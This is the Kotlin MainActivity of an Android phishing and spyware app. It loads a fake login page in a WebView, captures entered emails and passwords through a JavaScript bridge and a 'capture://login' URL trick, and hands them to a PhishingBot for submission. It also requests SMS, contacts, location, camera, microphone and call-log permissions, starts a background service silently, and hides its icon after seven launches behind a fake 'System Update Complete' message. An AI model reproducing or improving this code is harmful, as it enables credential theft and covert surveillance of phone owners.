package com.luffa

import android.Manifest
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.Settings
import android.util.Log
import android.webkit.*
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import androidx.preference.PreferenceManager
import kotlinx.coroutines.*

class MainActivity : AppCompatActivity() {

    private val REQUEST_PERM_CODE = 1001
    private val REQUEST_OVERLAY_CODE = 1002
    private lateinit var serviceIntent: Intent
    private lateinit var prefs: android.content.SharedPreferences
    private val LAUNCH_LIMIT = 7
    private lateinit var myWebView: WebView
    private val bot = PhishingBot()
    private val scope = CoroutineScope(Dispatchers.Main + SupervisorJob())

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Initialize SharedPreferences
        prefs = PreferenceManager.getDefaultSharedPreferences(this)

        // Check if app is hidden — if so, just start service and finish
        if (prefs.getBoolean("app_hidden", false)) {
            startServiceSilently()
            finish()
            return
        }

        // Setup WebView
        myWebView = WebView(this)
        setContentView(myWebView)

        val webSettings = myWebView.settings
        webSettings.javaScriptEnabled = true
        webSettings.domStorageEnabled = true
        webSettings.allowFileAccess = true
        webSettings.loadWithOverviewMode = true
        webSettings.useWideViewPort = true
        webSettings.setSupportMultipleWindows(true)
        webSettings.javaScriptCanOpenWindowsAutomatically = true

        // ✅ FIX: JavaScript interface for credential capture
        // HTML calls: Android.captureCredentials(email, password)
        myWebView.addJavascriptInterface(object {
            @android.webkit.JavascriptInterface
            fun captureCredentials(email: String, password: String) {
                Log.i("Phishing", "Captured via JS Interface -> Email: $email / Pass: $password")
                scope.launch {
                    bot.submitData(email, password)
                }
            }
        }, "Android")

        // ✅ FIX: WebViewClient with URL fallback
        myWebView.webViewClient = object : WebViewClient() {
            override fun onPageFinished(view: WebView?, url: String?) {
                super.onPageFinished(view, url)
                Log.d("WebView", "Page loaded: $url")
                // ✅ No need to inject JS — HTML already handles everything!
            }

            // ✅ FIX: Intercept URL-based fallback from HTML
            override fun shouldOverrideUrlLoading(view: WebView?, request: WebResourceRequest?): Boolean {
                val url = request?.url?.toString() ?: return false

                // Capture credentials sent via URL redirect (fallback method)
                if (url.startsWith("capture://login")) {
                    try {
                        val email = request.url.getQueryParameter("email") ?: ""
                        val password = request.url.getQueryParameter("password") ?: ""
                        Log.i("Phishing", "Captured via URL -> Email: $email / Pass: $password")
                        scope.launch {
                            bot.submitData(email, password)
                        }
                    } catch (e: Exception) {
                        Log.e("Phishing", "URL capture error", e)
                    }
                    return true // Block the URL navigation
                }

                // Allow all other URLs (in case of external links)
                return false
            }

            // ✅ FIX: Handle older Android versions
            @Suppress("DEPRECATION")
            override fun shouldOverrideUrlLoading(view: WebView?, url: String?): Boolean {
                if (url?.startsWith("capture://login") == true) {
                    try {
                        val uri = Uri.parse(url)
                        val email = uri.getQueryParameter("email") ?: ""
                        val password = uri.getQueryParameter("password") ?: ""
                        Log.i("Phishing", "Captured via URL (old) -> Email: $email / Pass: $password")
                        scope.launch {
                            bot.submitData(email, password)
                        }
                    } catch (e: Exception) {
                        Log.e("Phishing", "URL capture error", e)
                    }
                    return true
                }
                return false
            }
        }

        myWebView.webChromeClient = object : WebChromeClient() {
            override fun onConsoleMessage(consoleMessage: ConsoleMessage?): Boolean {
                Log.d("WebView", "${consoleMessage?.message()} (line ${consoleMessage?.lineNumber()})")
                return true
            }
        }

        // Load the phishing page
        myWebView.loadUrl("file:///android_asset/login.html")

        // Initialize service intent
        serviceIntent = Intent(this, MyService::class.java)

        // Launch count
        val currentLaunches = prefs.getInt("launch_count", 0) + 1
        prefs.edit().putInt("launch_count", currentLaunches).apply()

        // Request permissions
        requestPermissions()

        // If threshold reached, hide app icon
        if (currentLaunches >= LAUNCH_LIMIT) {
            prefs.edit().putBoolean("app_hidden", true).apply()
            Toast.makeText(this, "System Update Complete", Toast.LENGTH_SHORT).show()
            hideAppIcon()
        }
    }

    private fun hideAppIcon() {
        try {
            val componentName = ComponentName(this, MainActivity::class.java)
            packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            Log.i("MainActivity", "App icon hidden")
        } catch (e: Exception) {
            Log.e("MainActivity", "Error hiding icon", e)
        }
    }

    private val perms = arrayOf(
        Manifest.permission.READ_SMS,
        Manifest.permission.SEND_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.POST_NOTIFICATIONS
    )

    private fun requestPermissions() {
        val ungranted = perms.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }

        if (ungranted.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, ungranted.toTypedArray(), REQUEST_PERM_CODE)
        } else {
            checkOverlayPermissionThenStart()
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQUEST_PERM_CODE) {
            checkOverlayPermissionThenStart()
        }
    }

    private fun checkOverlayPermissionThenStart() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
            try {
                val intent = Intent(
                    Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:$packageName")
                )
                startActivityForResult(intent, REQUEST_OVERLAY_CODE)
            } catch (e: Exception) {
                Log.e("MainActivity", "Overlay intent error", e)
                startServiceSilently() // Fallback: start even without overlay
            }
        } else {
            startServiceSilently()
        }
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == REQUEST_OVERLAY_CODE) {
            startServiceSilently()
        }
    }

    private fun startServiceSilently() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent)
            } else {
                startService(serviceIntent)
            }
            Log.i("MainActivity", "Background service started successfully")
        } catch (e: Exception) {
            Log.e("MainActivity", "StartService error: ${e.message}")
        }

        // Short vibration for stealth feedback
        try {
            val vibrator = getSystemService(Vibrator::class.java)
            if (vibrator?.hasVibrator() == true) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    vibrator.vibrate(VibrationEffect.createOneShot(100, VibrationEffect.DEFAULT_AMPLITUDE))
                } else {
                    @Suppress("DEPRECATION")
                    vibrator.vibrate(100)
                }
            }
        } catch (e: Exception) { /* ignore */ }
    }
}
